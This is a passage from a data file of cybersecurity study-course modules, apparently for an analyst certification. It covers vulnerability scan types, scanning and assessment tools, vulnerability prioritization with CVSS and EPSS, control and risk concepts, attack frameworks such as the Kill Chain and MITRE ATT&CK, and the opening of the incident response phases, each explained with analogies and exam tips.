          "Passive examples: Sniffing or monitoring traffic, reviewing logs, passive asset discovery, and OSINT.",
          "Active examples: Port scanning, banner grabbing, service enumeration, and vulnerability probes.",
        ],
        remember:
          "Passive is a bird watcher with binoculars: you observe from a distance and never disturb anything. Active is a doctor checking reflexes: you touch the patient to get better answers, but you might cause a reaction.",
        examTip:
          "Fragile or business-critical system, or you cannot risk disruption = passive. Need the most complete and accurate results = active, ideally in a maintenance window. Probes sent, ports scanned, or banners grabbed = active (banner grabbing connects to the service). Only watching traffic = passive.",
      },
      {
        heading: "Scan Types: Internal vs External",
        explain:
          "Where the scanner sits decides what it can see. Each view finds different problems.",
        points: [
          "Internal scan: Run from inside the network to find issues an insider or an attacker who already got in could use, such as missing patches and weak configurations.",
          "External scan: Run from the internet to find what an outside attacker can see, such as exposed services and perimeter weaknesses.",
          "Use together: Both are needed for a full picture of exposure.",
        ],
        remember:
          "Checking a house. External = walking around outside to see which doors and windows a burglar could try. Internal = walking through the rooms to see what a burglar could reach once inside. You need both walks.",
        examTip:
          "Insider threat, an attacker who already got in, or lateral movement = internal scan. Internet-facing website, firewall, or perimeter exposure = external scan. 'What can the public internet see?' = external. PCI DSS needs both.",
      },
      {
        heading: "Scan Types: Agent vs Agentless",
        explain:
          "This describes HOW the scanner collects data: with software on the device, or from across the network.",
        points: [
          "Agent-based scan: A small program installed on each device collects detailed host information (installed software, local configuration, patch level) and reports back, even when the device is off the corporate network.",
          "Agentless scan: A central scanner assesses devices over the network without installing anything. It is easier to deploy but sees less detail.",
          "Common mix-up: Agentless scans can still be credentialed (using SSH, WMI, or SMB). 'Agent' and 'credentials' are different ideas.",
        ],
        remember:
          "An agent is a security guard stationed inside each building who sees everything and reports back, even when the building is off the main road. Agentless is a patrol car driving past and checking each building from the street. The guard sees more, but you must hire one for every building.",
        examTip:
          "Cannot install software (legacy, OT, locked-down devices) = agentless. Need deep host details, or remote laptops that are often off the network = agent-based. Fast deployment across many devices = agentless. Do not assume agentless means non-credentialed: they are separate questions.",
      },
      {
        heading: "Scan Types: Credentialed vs Non-Credentialed",
        explain:
          "This describes whether the scanner logs in to the target. Logging in reveals far more.",
        points: [
          "Credentialed scan: Uses a valid account to inspect the system from the inside: patch levels, installed software, configuration, and permissions. It gives more accurate results and fewer false positives.",
          "Non-credentialed scan: Has no login and sees only what an outside user could see, such as open ports and exposed services. It simulates an attacker with no access.",
          "Protect the scan account: use least privilege, a strong secret in a vault, and restrict where it can be used.",
        ],
        remember:
          "Non-credentialed is a stranger standing outside who can only see the front of the house. Credentialed is a home inspector with a key who can check the wiring, the attic, and the locks inside. The inspector finds far more problems.",
        examTip:
          "'What could an outside attacker see?' = non-credentialed. Missing patches, configuration problems, or too many false positives in results = switch to credentialed. A scanner account with domain admin rights is a risk, so use least privilege.",
      },
      {
        heading: "Discovery Scanning",
        explain:
          "Before checking for vulnerabilities, discover what exists on the network and what each thing is.",
        points: [
          "Discovery scan: Finds live hosts, services, and applications on a network. It is the first step and feeds the asset inventory.",
          "Mapping scans: Build a picture of devices and how they connect, showing topology and communication paths.",
          "Device fingerprinting: Identifies the operating system, software version, or device type from how it responds.",
        ],
        remember:
          "Exploring a new city. Discovery = finding out which buildings exist. Mapping = drawing the streets that connect them. Fingerprinting = reading the sign on each building to learn what it is (bank, school, warehouse). Do this before inspecting anything in detail.",
        examTip:
          "Which hosts and services are alive = discovery scan. Draw the network layout and connections = mapping scan. Identify the OS or device type from how it responds = device fingerprinting. Discovery comes first, then vulnerability scanning.",
      },
      {
        heading: "Security Baseline Scanning",
        explain:
          "A baseline scan checks whether systems match an approved secure standard.",
        points: [
          "Security baseline scanning: Compares system settings against a defined standard to find deviations (configuration drift).",
          "PCI DSS: Payment Card Industry Data Security Standard. Requirements for protecting cardholder data, including regular vulnerability scans.",
          "CIS Benchmarks: Center for Internet Security secure-configuration guides for operating systems, browsers, cloud platforms, and applications.",
          "ISO 27000 series: International standards for an information security management system. ISO 27001 is the certifiable standard.",
        ],
        remember:
          "A report card. The standard is the answer key, and the scan grades your systems against it. PCI DSS = the answer key for card payments. CIS Benchmarks = the answer key for hardening settings. ISO 27000 = the answer key for the whole security program.",
        examTip:
          "Credit card data = PCI DSS. Secure configuration settings for an OS or cloud platform = CIS Benchmarks. Company-wide security management system or certification = ISO 27001 (part of the ISO 27000 series). A system that has drifted away from approved settings = baseline deviation.",
      },
    ],
  },
  {
    id: "domain-2-2",
    title: "Analyzing Output from Vulnerability Assessment Tools",
    domain: "Domain 2.0",
    domainName: "Vulnerability Management",
    module: "2.2",
    moduleName: "Vulnerability Tool Output",
    description:
      "Network scanners, Nmap and other multipurpose tools, web application scanners, vulnerability scanners, cloud assessment tools, breach and attack simulation, and how to read scan output.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: AlertTriangle,
    estimatedTime: "90 minutes",
    sections: [
      {
        heading: "Network Scanning and Mapping",
        explain:
          "These tools find which devices are alive and which ports are open. That shows what is reachable, not what is wrong inside.",
        points: [
          "Angry IP Scanner: A fast, simple scanner that finds active hosts and open ports in an IP range.",
          "Masscan: A very high-speed port scanner that can scan huge ranges quickly.",
        ],
        remember:
          "Counting which lights are on in a huge apartment block. Angry IP Scanner = a quick walk past to see which windows are lit. Masscan = a helicopter flying over the whole city at once. Both tell you what is on, not what is wrong inside.",
        examTip:
          "Scan a huge range as fast as possible = Masscan. Simple, quick check of which hosts are alive in a range = Angry IP Scanner. Both show live hosts and open ports only; they do not replace a vulnerability scanner. Fast scans can overload fragile devices.",
      },
      {
        heading: "Multipurpose Tools",
        explain:
          "These tools combine discovery, reconnaissance, and exploitation in one toolkit.",
        points: [
          "Nmap: Discovers hosts, open ports, service versions, and operating systems, and can run scripts (NSE) for further checks.",
          "Metasploit Framework (MSF): A penetration testing framework that validates vulnerabilities by safely exploiting them. Practice targets such as Metasploitable are used in labs.",
          "Maltego: A link-analysis tool that draws relationships between people, domains, IPs, and organizations.",
          "Recon-ng: An open-source reconnaissance framework that automates OSINT collection.",
        ],
        remember:
          "A detective's kit. Nmap = the map and magnifying glass that shows hosts, ports, services, and operating systems. Metasploit = the lock-picking set that proves a door can really be opened. Maltego = the corkboard with red string. Recon-ng = the assistant who searches public sources for you.",
        examTip:
          "Hosts, open ports, service versions, and OS = Nmap. Prove a vulnerability is real by exploiting it = Metasploit (only with written authorization). Visual relationships between domains, IPs, and people = Maltego. Automated OSINT collection = Recon-ng.",
      },
      {
        heading: "Reading Nmap Output",
        explain:
          "The exam gives you scan output and asks what it means. Learn the common flags and the three port states.",
        points: [
          "Common flags: -sS (SYN scan), -sV (service versions), -O (OS detection), -sU (UDP scan), -Pn (skip host discovery, treat host as up), -p- (all 65535 ports), -A (aggressive: OS, version, scripts, traceroute).",
          "Open: A service is listening and accepting connections.",
          "Closed: The port is reachable, but nothing is listening.",
          "Filtered: A firewall or filter blocks the probe, so Nmap cannot tell whether the port is open.",
          "Risk reading: Unneeded open services (telnet, FTP, SMB exposed to the internet), old version numbers, and unexpected ports are the findings to report.",
        ],
        remember:
          "Knocking on doors. Open = someone answers. Closed = nobody home but the door is reachable. Filtered = a guard at the gate swallows your knock and says nothing. Version numbers tell you how old the lock is.",
        examTip:
          "'Filtered' means a firewall is in the way, not that the port is closed. Need to know what software and version is running = -sV. Host blocks ping and you still want to scan it = -Pn. Telnet (23) or FTP (21) open = insecure cleartext protocols. A version known to be vulnerable is a finding even if the scanner did not flag it.",
      },
      {
        heading: "Web Application Scanners",
        explain:
          "These tools test websites and web servers for flaws in the application code and in the server it runs on.",
        points: [
          "Burp Suite: A web testing platform with an intercepting proxy to inspect and modify requests, and scanners for SQL injection, XSS, and authentication weaknesses.",
          "Zed Attack Proxy (ZAP): A free, open-source web application scanner and intercepting proxy for automated and manual testing.",
          "Nikto: A web server scanner that finds dangerous files, outdated server software, and misconfigurations.",
        ],
        remember:
          "Three inspectors for a shop. Burp Suite = the professional who stands between you and the shop, reads and changes every message, and tests the checkout for tricks. ZAP = the same job done by a free community inspector. Nikto = the building inspector who checks the structure for dangerous leftovers and old parts.",
        examTip:
          "SQL injection, XSS, or intercepting and modifying web requests = Burp Suite or ZAP. Free and open-source web app scanner = ZAP. Outdated server software, default files, or web server misconfiguration = Nikto. Nikto checks the web SERVER; Burp and ZAP test the web APPLICATION.",
      },
      {
        heading: "Vulnerability Scanners",
        explain:
          "These tools compare systems with large databases of known flaws and report missing patches and weak settings.",
        points: [
          "Nessus: A widely used commercial vulnerability scanner for missing patches and misconfigurations. Findings are rated Critical, High, Medium, Low, and Info.",
          "Nuclei: A fast scanner that uses community-written templates, each checking for one specific known issue.",
          "Open Vulnerability Assessment Scanner (OpenVAS): A free, open-source vulnerability scanner.",
          "Reading results: Each finding has a severity, a CVE or plugin ID, the affected host and port, and a recommended fix. Validate important findings.",
        ],
        remember:
          "A doctor's checkup. Nessus = the well-known clinic that tests for many known conditions. OpenVAS = a free community clinic doing a similar checkup. Nuclei = a quick test strip: each template checks for exactly one known problem, so new tests can be added fast.",
        examTip:
          "Missing patches and configuration issues from a broad commercial scanner = Nessus. Free open-source scanner = OpenVAS. Quick scanning with community templates for a specific new flaw = Nuclei. An 'Info' finding is not a vulnerability. A scanner finding is a lead to verify, not proof, because false positives happen.",
      },
      {
        heading: "Cloud Infrastructure Assessment Tools",
        explain:
          "These tools check cloud accounts, containers, and Infrastructure as Code for risky settings, exposed secrets, and compliance gaps.",
        points: [
          "ScoutSuite: A multi-cloud auditing tool that reports risky configuration across providers.",
          "Prowler: Checks a cloud account against security best practices and compliance benchmarks (such as CIS).",
          "Trivy: Scans container images, Kubernetes, code repositories, and IaC for vulnerabilities, secrets, and misconfigurations.",
          "Checkov: Scans Infrastructure as Code (such as Terraform) for misconfigurations before deployment.",
        ],
        remember:
          "Building a house. Checkov = checking the blueprint before any bricks are laid. Trivy = inspecting the delivered materials (container images) for rot and hidden keys. ScoutSuite = a survey of the finished neighborhood across several cities. Prowler = a compliance inspector with a checklist.",
        examTip:
          "Audit more than one cloud provider = ScoutSuite. Check a cloud account against CIS or compliance benchmarks = Prowler. Scan container images or repos for vulnerabilities and exposed secrets = Trivy. Find misconfigurations in Terraform before deployment = Checkov ('shift left': fix it before it goes live).",
      },
      {
        heading: "Breach and Attack Simulation (BAS) Tools",
        explain:
          "BAS tools do not look for vulnerabilities. They test whether your defenses detect and stop real attacker techniques.",
        points: [
          "Atomic Red Team: A library of small, individual tests, each simulating one ATT&CK technique, to check that a detection or control works.",
          "Caldera: An automated adversary emulation platform that chains techniques into a realistic multi-step attack based on ATT&CK.",
        ],
        remember:
          "A fire drill. Atomic Red Team = lighting one small, safe flame to see if one smoke alarm goes off. Caldera = running a whole automated drill that acts out a realistic fire from start to finish. The point is to test whether your alarms and your team react.",
        examTip:
          "A small test of one technique to check a detection rule = Atomic Red Team. Automated, multi-step adversary emulation = Caldera. 'Does our SOC detect this technique?' = BAS, not a vulnerability scanner. Run BAS with approval and in a controlled way.",
      },
    ],
  },
  {
    id: "domain-2-3",
    title: "Analyzing Data to Prioritize and Mitigate Vulnerabilities",
    domain: "Domain 2.0",
    domainName: "Vulnerability Management",
    module: "2.3",
    moduleName: "Vulnerability Prioritization",
    description:
      "Prioritization criteria, true and false results, CVSS and EPSS scoring, context awareness, mitigation strategies, compensating controls, and validation of remediation.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: ListOrdered,
    estimatedTime: "90 minutes",
    sections: [
      {
        heading: "Prioritization Criteria",
        explain:
          "No team can fix everything at once. Analysts rank findings by how easily they can be exploited, whether attackers use them, and what is at stake.",
        points: [
          "Exploitability: How easily an attacker can use the flaw (remote, no login needed, public exploit code).",
          "Active exploitation and threat intelligence: Evidence that attackers are using the flaw now, such as inclusion in CISA's Known Exploited Vulnerabilities (KEV) catalog.",
          "Asset value: How important the system or data is to the business.",
          "Impact: How much damage a successful attack would cause.",
          "Patch and remediation availability: Whether a fix or workaround exists.",
        ],
        remember:
          "A hospital emergency room triages patients: how bad is it (impact), how fast is it getting worse (active exploitation), how easy is it to treat (exploitability), who is the patient (asset value), and is a treatment available (patch). Treat the most urgent first, not the first to arrive.",
        examTip:
          "Threat intel says a flaw is exploited right now = move it to the top. A medium-score flaw on a critical server with customer data can outrank a high-score flaw on a test machine. No patch available = use mitigations or compensating controls. Do not prioritize by CVSS alone.",
      },
      {
        heading: "True and False Results",
        explain:
          "Scanners are not perfect. Every result is right or wrong in one of four ways.",
        points: [
          "True positive: A real vulnerability is correctly reported.",
          "False positive: A vulnerability is reported but does not exist.",
          "True negative: No vulnerability exists and none is reported.",
          "False negative: A real vulnerability exists but the scanner missed it.",
        ],
        remember:
          "A smoke alarm. True positive = fire and the alarm rings. False positive = burnt toast and the alarm rings. True negative = no fire and no alarm. False negative = a real fire and the alarm stays silent. The silent alarm during a real fire is the dangerous one.",
        examTip:
          "Scanner reports a flaw that is not there = false positive (wastes time; validate manually). Scanner misses a real flaw = false negative, the most dangerous because nobody knows the risk exists. Fix false negatives with credentialed scans, updated plug-ins, and a second tool. Fix false positives by validating findings.",
      },
      {
        heading: "Scoring Methods: CVSS",
        explain:
          "CVSS turns the technical severity of a flaw into a number from 0 to 10 so flaws can be compared.",
        points: [
          "Common Vulnerability Scoring System (CVSS): A standard way to rate severity. Ratings: None 0.0, Low 0.1 to 3.9, Medium 4.0 to 6.9, High 7.0 to 8.9, Critical 9.0 to 10.0.",
          "Base metrics: Inherent qualities that do not change, such as Attack Vector (AV), Attack Complexity (AC), Privileges Required (PR), User Interaction (UI), Scope (S), and the impact on Confidentiality, Integrity, and Availability (C, I, A).",
          "Temporal metrics: Factors that change over time, such as exploit code availability and patch status. CVSS 4.0 renames this group 'Threat'.",
          "Environmental metrics: Adjustments for your own environment, such as how important the asset is and what controls exist.",
        ],
        remember:
          "A storm warning. CVSS is how strong the storm is if it hits. Base = the storm's strength on paper. Temporal = how the forecast changes as time passes (exploit code appears, a patch is released). Environmental = how bad it is for your town specifically.",
        examTip:
          "Score that never changes and is the same everywhere = base. Changes as exploits appear or patches are released = temporal. Adjusted for your own systems and controls = environmental. AV:N (network) means exploitable remotely, which is worse than AV:L (local). PR:N means no login needed. Combine CVSS with threat intel and asset context rather than relying on one number.",
      },
      {
        heading: "Scoring Methods: EPSS",
        explain:
          "CVSS says how bad a flaw could be. EPSS says how likely it is to be attacked.",
        points: [
          "Exploit Prediction Scoring System (EPSS): A model that estimates the probability (0 to 1, or 0 to 100 percent) that a vulnerability will be exploited in the wild in the next 30 days.",
          "Using it with CVSS: A flaw with a high CVSS and a high EPSS is urgent. A high CVSS with a very low EPSS may wait behind more likely threats.",
          "Active exploitation: A flaw listed in CISA KEV is already being exploited, whatever its score.",
        ],
        remember:
          "A weather service reports two things: how strong the storm is (CVSS) and the chance it will hit your town this week (EPSS). A mild storm that is certain to hit can be more urgent than a huge storm that will almost surely miss.",
        examTip:
          "CVSS = how severe? EPSS = how likely to be exploited? A question asking which tool helps focus on flaws attackers are likely to exploit soon = EPSS. Known exploited = highest priority. Best practice combines CVSS, EPSS, asset value, and context.",
      },
      {
        heading: "Context Awareness",
        explain:
          "The same flaw can be a crisis on one system and a minor issue on another. Network location changes real risk.",
        points: [
          "Internal: Systems inside the network. An attacker usually needs internal access first.",
          "External: Internet-facing systems that anyone can reach directly.",
          "Isolated: Systems with little or no connectivity (air-gapped or tightly restricted), which are harder to reach.",
        ],
        remember:
          "A leaky window. On the street-facing front of the house (external), anyone walking by can use it. In an interior room (internal), a burglar must get into the house first. In a locked vault with no way in (isolated), it barely matters. Same flaw, very different urgency.",
        examTip:
          "Same CVSS score on an internet-facing web server and an isolated lab machine = fix the external one first. Isolation lowers priority but does not remove the vulnerability (removable media can still bring in an attack). A question that gives you network location is hinting that context decides the order.",
      },
      {
        heading: "Mitigation Strategies",
        explain:
          "After ranking, the team decides how to reduce risk. The best answer is a patch, but when that is impossible, other controls and formal decisions fill the gap.",
        points: [
          "Attack surface management: Continually finding and reducing exposed assets, ports, services, and accounts.",
          "Secure coding best practices: Input validation, parameterized queries, and secure design to prevent flaws in new code.",
          "Patching and configuration management: Applying updates and maintaining approved secure settings.",
          "Exceptions: A formally approved, documented, time-limited decision to accept a risk when remediation cannot be done now.",
          "Compensating controls: Alternative controls that reduce the risk when the main fix is impossible, such as network segmentation, firewall rules, MFA, extra monitoring, or access restrictions.",
        ],
        remember:
          "Protecting a village. Attack surface management = closing unused gates. Secure coding = building strong walls from the start. Patching = repairing known cracks. Exception = the mayor signing off that one crack stays for now. Compensating control = extra guards posted at the crack until it is repaired.",
        examTip:
          "Legacy system cannot be patched or a patch would break production = request a documented exception AND add compensating controls (segmentation, firewall rules, MFA, monitoring). An exception is valid only if it is approved, documented, and time-limited. Reducing exposed services and unused assets = attack surface management. Preventing injection in new code = secure coding.",
      },
      {
        heading: "Validation of Remediation",
        explain:
          "A fix is not finished until someone proves it worked.",
        points: [
          "Rescanning: Scan again after remediation to confirm the finding is gone.",
          "Verification testing: Test that the fix actually removes the weakness (for example, retry the exploit or check the configuration).",
          "Security monitoring: Keep watching so fixed issues do not return or get exploited meanwhile.",
        ],
        remember:
          "Fixing a leaking pipe. Rescanning = turning the water back on and looking for drips. Verification = pressure-testing the repair. Monitoring = checking again next week in case it leaks again. You do not say the pipe is fixed until you have tested it.",
        examTip:
          "Patch applied and ticket about to be closed = the next step is to rescan to confirm. Patch applied but the scanner still shows the flaw = investigate (failed install, reboot needed, wrong scan, or a false positive). Vulnerabilities that keep returning = review configuration management and add monitoring.",
      },
    ],
  },
  {
    id: "domain-2-4",
    title: "Control Types, Risk, and Vulnerability Management Concepts",
    domain: "Domain 2.0",
    domainName: "Vulnerability Management",
    module: "2.4",
    moduleName: "Controls, Risk, and Governance",
    description:
      "Control types and functions, risk concepts, risk management strategies, policies and governance, SLOs, application security testing, and third-party risk.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: ShieldCheck,
    estimatedTime: "100 minutes",
    sections: [
      {
        heading: "Control Types",
        explain:
          "Controls are grouped by how they are delivered: rules for people, technology, or the physical world.",
        points: [
          "Administrative controls: Policies, procedures, standards, and training that guide how people behave.",
          "Technical controls: Hardware or software protections such as firewalls, antivirus, encryption, IDS/IPS, and MFA.",
          "Physical controls: Measures that protect facilities and equipment, such as locks, fences, guards, cameras, and biometric door readers.",
        ],
        remember:
          "A school. Administrative = the rulebook and safety training for staff. Technical = the electronic gate and the software on the cameras. Physical = the fence, the locked doors, and the guard at the entrance. Rules for people, tools in technology, barriers in the real world.",
        examTip:
          "Policy, procedure, standard, or training = administrative. Firewall, encryption, MFA, or IDS = technical. Lock, fence, guard, camera, or badge reader = physical. Questions give an example and ask for the type, so match the example first.",
      },
      {
        heading: "Control Functions",
        explain:
          "Controls are also grouped by what they do around an incident: stop it, spot it, react to it, or repair the damage.",
        points: [
          "Preventative: Stops an incident before it happens. Examples: firewall rules, MFA, access control, security training, routine patching.",
          "Detective: Finds and alerts on suspicious activity. Examples: SIEM, IDS, log monitoring, audits, cameras.",
          "Responsive: Acts during or right after an event to contain it. Examples: isolating a host, blocking an IP through SOAR, disabling a compromised account, running the incident response plan.",
          "Corrective: Restores systems and fixes the cause after an incident. Examples: restoring from backup, patching the exploited flaw, rebuilding a system, disaster recovery.",
        ],
        remember:
          "A house fire. Preventative = fireproof wiring and not leaving the stove on. Detective = the smoke alarm. Responsive = the sprinklers and the fire brigade putting it out. Corrective = rebuilding the kitchen and fixing the faulty wire.",
        examTip:
          "Stops it before it happens = preventative. Alerts or logs after something suspicious happens = detective. Contains or limits damage as it happens = responsive. Restores or fixes the root cause afterward = corrective. Patching in advance is preventative, but patching the exploited hole after a breach is corrective. Read what the control is DOING in the scenario.",
      },
      {
        heading: "Risk Concepts",
        explain:
          "Risk never reaches zero. These terms describe the risk before controls, after controls, and how much leadership will tolerate.",
        points: [
          "Inherent risk: The risk that exists before any controls are applied.",
          "Residual risk: The risk that remains after controls are applied.",
          "Risk appetite: The amount of risk the organization is willing to accept to pursue its goals.",
          "Flow: Inherent risk, then controls applied, then residual risk, which is compared with risk appetite.",
        ],
        remember:
          "Driving. Inherent risk = the danger of driving with no seatbelt, no airbags, and no rules. Controls = seatbelt, airbags, and speed limits. Residual risk = the danger that is still there. Risk appetite = how much danger you will accept to get to work on time.",
        examTip:
          "Risk before any controls = inherent. Risk left after controls = residual. If residual risk is higher than the risk appetite, add controls or pick another strategy. Residual risk is never zero. 'How much risk leadership will tolerate' = risk appetite.",
      },
      {
        heading: "Risk Management Strategies",
        explain:
          "When a risk is identified, an organization has four basic choices.",
        points: [
          "Accept: Knowingly live with the risk because the impact or likelihood is low or the cost of control is too high. It should be documented and approved.",
          "Transfer: Shift the financial impact to another party, for example by buying cyber insurance or outsourcing.",
          "Avoid: Stop the activity that creates the risk, for example by shutting down an insecure service.",
          "Mitigate: Reduce likelihood or impact with controls such as patching, MFA, or segmentation.",
        ],
        remember:
          "A rainy day. Accept = go out and get wet because it is only a drizzle. Transfer = take a taxi so the weather becomes the driver's problem (insurance). Avoid = stay home. Mitigate = take an umbrella and wear a raincoat.",
        examTip:
          "Insurance or outsourcing = transfer. Shutting down a risky service or dropping the activity = avoid. Patching, MFA, or segmentation = mitigate. Leadership signs off to live with it = accept. Insurance moves the cost but does not remove the risk itself.",
      },
      {
        heading: "Policies, Governance, SLOs, and SLAs",
        explain:
          "Written rules, oversight, and measurable targets keep security work consistent and aligned with the business.",
        points: [
          "Policies: Formal documents stating requirements and expected behavior.",
          "Governance: The framework for directing, overseeing, and checking security activities so they meet business goals and compliance requirements.",
          "Service-level objective (SLO): A measurable internal target, such as patch critical flaws within 7 days or 99.9 percent uptime.",
          "Service-level agreement (SLA): An agreement, often with a customer or vendor, that sets the expected service and often the consequences if it is missed. SLOs are the targets that support an SLA.",
        ],
        remember:
          "A football league. Policy = the rulebook. Governance = the officials who make sure every team follows the rules. SLO = the target on the coach's whiteboard (win 9 of 10). SLA = the signed contract that says what happens if you do not.",
        examTip:
          "Formal document of what is and is not allowed = policy. Oversight, compliance, and alignment with business goals = governance. A number you can measure internally = SLO. An agreement with consequences, often with a vendor or customer = SLA. A remediation deadline by severity is a classic SLO example.",
      },
      {
        heading: "Application Security",
        explain:
          "Application security testing finds weaknesses in software, either by reading the code or by attacking the running program.",
        points: [
          "Static Application Security Testing (SAST): Analyzes source code, bytecode, or binaries without running the program. It finds issues early and can point to the line of code, but can give false positives.",
          "Dynamic Application Security Testing (DAST): Tests a running application from the outside, with no source code, like an attacker would. It finds runtime issues but cannot point to the exact line.",
          "Software Assurance Maturity Model (SAMM): A framework from OWASP for measuring and improving how mature an organization's software security practices are.",
        ],
        remember:
          "Checking a car. SAST = reading the blueprints and engine design before the car is built, looking for mistakes. DAST = taking the finished car on a test drive and trying to make it fail. SAMM = the grading chart that shows how mature the whole car factory is at building safe cars.",
        examTip:
          "Has source code and the app is not running = SAST (shift left, early in the SDLC). Testing a live app from outside with no code = DAST. Measuring how mature the development security program is = SAMM. Use both SAST and DAST because they find different problems.",
      },
      {
        heading: "Third-Party Risk",
        explain:
          "Your software and hardware come from many sources. Weaknesses in suppliers and components enter your environment even when your own work is secure.",
        points: [
          "Supply chain risk: Threats introduced through vendors, suppliers, service providers, software updates, or hardware.",
          "Software Composition Analysis (SCA): Identifies third-party and open-source components in an application and checks them for known vulnerabilities and license issues.",
          "Software Bill of Materials (SBOM): A detailed inventory of all components, libraries, and versions in an application.",
        ],
        remember:
          "A packaged meal. The SBOM is the ingredients label that lists everything inside. SCA is the lab test that checks each ingredient for contamination. Supply chain risk is the farm that grew a bad ingredient: you did not grow it, but it is still in your meal.",
        examTip:
          "A list of every library and version in an application = SBOM. Scanning those components for known flaws and license problems = SCA. A new flaw like Log4j appears and you must find which apps use it = check the SBOM. A compromised vendor update or tampered component = supply chain attack.",
      },
    ],
  },
  // ===================== DOMAIN 3.0 INCIDENT RESPONSE AND MANAGEMENT (24%) =====================
  {
    id: "domain-3-1",
    title: "Attack Methodologies and Frameworks",
    domain: "Domain 3.0",
    domainName: "Incident Response and Management",
    module: "3.1",
    moduleName: "Attack Methodology Frameworks",
    description:
      "The Cyber Kill Chain, the Diamond Model of Intrusion Analysis, and the MITRE ATT&CK framework, and when to use each.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: Brain,
    estimatedTime: "75 minutes",
    sections: [
      {
        heading: "Cyber Kill Chain",
        explain:
          "The Lockheed Martin Cyber Kill Chain breaks an attack into 7 linear phases. If defenders break the chain at any phase, the attack fails.",
        points: [
          "Reconnaissance: The attacker gathers information about the target, such as employees, email addresses, and exposed systems.",
          "Weaponization: The attacker builds or prepares the malicious payload, such as a malware-laden document.",
          "Delivery: The payload is sent to the target through email, a website, USB, or another channel.",
          "Exploitation: A vulnerability or user action triggers the attacker's code to run.",
          "Installation: Malware or a backdoor is installed to keep access.",
          "Command and Control (C2): The compromised system connects to the attacker's server so it can be controlled remotely.",
          "Actions on Objectives: The attacker reaches the goal, such as stealing data, encrypting files, or disrupting services.",
        ],
        remember:
          "Order: Recon, Weaponize, Deliver, Exploit, Install, C2, Actions. A burglary: case the house, build the tools, get the tools to the door, break in, hide a key under the mat, phone the boss, take the goods. Stop the burglar at any step and the burglary fails.",
        examTip:
          "Match the scenario to the phase. Phishing email sent = Delivery. Code runs after the user opens the attachment = Exploitation. A backdoor or scheduled task is planted = Installation. Regular beaconing to an external server = C2. Data copied out = Actions on Objectives. The kill chain is linear and focused on the perimeter, while ATT&CK is not a strict sequence.",
      },
      {
        heading: "Diamond Model of Intrusion Analysis",
        explain:
          "The Diamond Model describes every intrusion event with four connected features. Analysts pivot between them to learn more about an attack.",
        points: [
          "Adversary: The person, group, or organization behind the attack.",
          "Capability: The tools, malware, and exploits the adversary uses.",
          "Infrastructure: The resources used to reach the victim, such as IP addresses, domains, and C2 servers.",
          "Victim: The target: a person, organization, system, or data.",
          "Pivoting: Moving from one feature to another to find more. For example, a known C2 domain (infrastructure) can lead to the adversary and to other victims.",
          "Meta-features: Extra context for each event, such as timestamp, phase, result, direction, methodology, and resources.",
        ],
        remember:
          "A diamond with four corners: Adversary, Capability, Infrastructure, Victim. It is a detective's pin board. Find the getaway car (infrastructure) and you can trace who drives it (adversary) and which other houses it visited (victims).",
        examTip:
          "Capability = tools (malware, exploits). Infrastructure = what the attacker uses to reach the victim (IPs, domains, C2). A question about relating adversary, victim, tools, and infrastructure to support attribution or pivoting = Diamond Model. The Diamond Model describes an event; the Kill Chain describes the steps over time.",
      },
      {
        heading: "MITRE ATT&CK",
        explain:
          "ATT&CK is a public knowledge base of real attacker behavior, organized as tactics (goals) and techniques (methods). It is the common language of detection and hunting.",
        points: [
          "Reconnaissance: Gathering information about the target before the attack.",
          "Resource Development: Building or buying infrastructure, accounts, and tools.",
          "Initial Access: Getting into the environment (for example phishing, exploiting a public app).",
          "Execution: Running malicious code.",
          "Persistence: Keeping access across restarts and credential changes.",
          "Privilege Escalation: Gaining higher permissions.",
          "Defense Evasion: Avoiding detection (disabling security tools, clearing logs).",
          "Credential Access: Stealing usernames, passwords, and tokens.",
          "Discovery: Learning about systems, users, and the network.",
          "Lateral Movement: Moving from one system to another.",
          "Collection: Gathering the data of interest.",
          "Command and Control: Communicating with compromised systems.",
          "Exfiltration: Stealing data out of the environment.",
          "Impact: Disrupting, destroying, or manipulating systems and data (for example ransomware encryption or data wiping).",
          "Sub-techniques: More specific versions of a technique. The ATT&CK Navigator can color techniques to build a heat map of coverage.",
        ],
        remember:
          "Fourteen tactics: attackers must get in (Recon to Initial Access), run and stay (Execution, Persistence), grow and hide (Privilege Escalation, Defense Evasion), explore and move (Credential Access, Discovery, Lateral Movement), take (Collection, C2, Exfiltration), and cause damage (Impact). Tactic = why, technique = how, procedure = how one group does it.",
        examTip:
          "Tactic is the goal (Persistence). Technique is the method (Scheduled Task). Procedure is how a specific group does it. ATT&CK is not a strict sequence: attackers can skip or repeat tactics. Use it for threat hunting, detection gap analysis, and red or purple team planning. 'Ransomware encrypts files' maps to Impact; 'dumping passwords from memory' maps to Credential Access.",
      },
      {
        heading: "Choosing the Right Framework",
        explain:
          "The exam often asks which framework fits a situation. The three models answer different questions.",
        points: [
          "Cyber Kill Chain: Linear, 7 phases. Best for understanding the stages of an attack and where to interrupt it.",
          "Diamond Model: Four features of an intrusion event. Best for analysis, relationships, pivoting, and attribution.",
          "MITRE ATT&CK: Detailed, non-linear matrix of tactics and techniques. Best for detection engineering, hunting, and mapping behavior.",
        ],
        remember:
          "Kill Chain = the story from start to finish. Diamond = the relationships between the people and things involved. ATT&CK = the encyclopedia of attacker moves.",
        examTip:
          "'Where in the attack lifecycle can we stop this?' = Kill Chain. 'Relate adversary, infrastructure, capability, and victim' = Diamond Model. 'Map observed behavior to known techniques, or find detection gaps' = ATT&CK. If the question says 'linear sequence', think Kill Chain.",
      },
    ],
  },
  {
    id: "domain-3-2",
    title: "Incident Response Process",
    domain: "Domain 3.0",
    domainName: "Incident Response and Management",
    module: "3.2",
    moduleName: "Incident Response Process",
    description:
      "The incident response phases in order: preparation, detection, analysis, containment, eradication, recovery, and post-incident activity.",
    lastUpdated: "2026-10-19",
    access: "Free",
    icon: Zap,
    estimatedTime: "75 minutes",
    sections: [
      {
        heading: "Phase 1: Preparation",
        explain:
          "Everything done before an incident so the team can respond quickly and calmly. It is the most important phase because it decides how well every other phase goes.",
        points: [
          "Policies and plans: A written incident response plan, communication plan, and playbooks.",
          "People: Defined roles, contact lists, and an escalation path. Training and exercises.",
          "Tools: Logging, SIEM, EDR, forensic tools, and a clean place to work.",
          "Access: Pre-approved authority to isolate systems and make decisions.",
        ],
        remember:
          "A fire drill and a fire extinguisher on the wall before any fire. When the alarm rings, nobody has time to write the plan.",
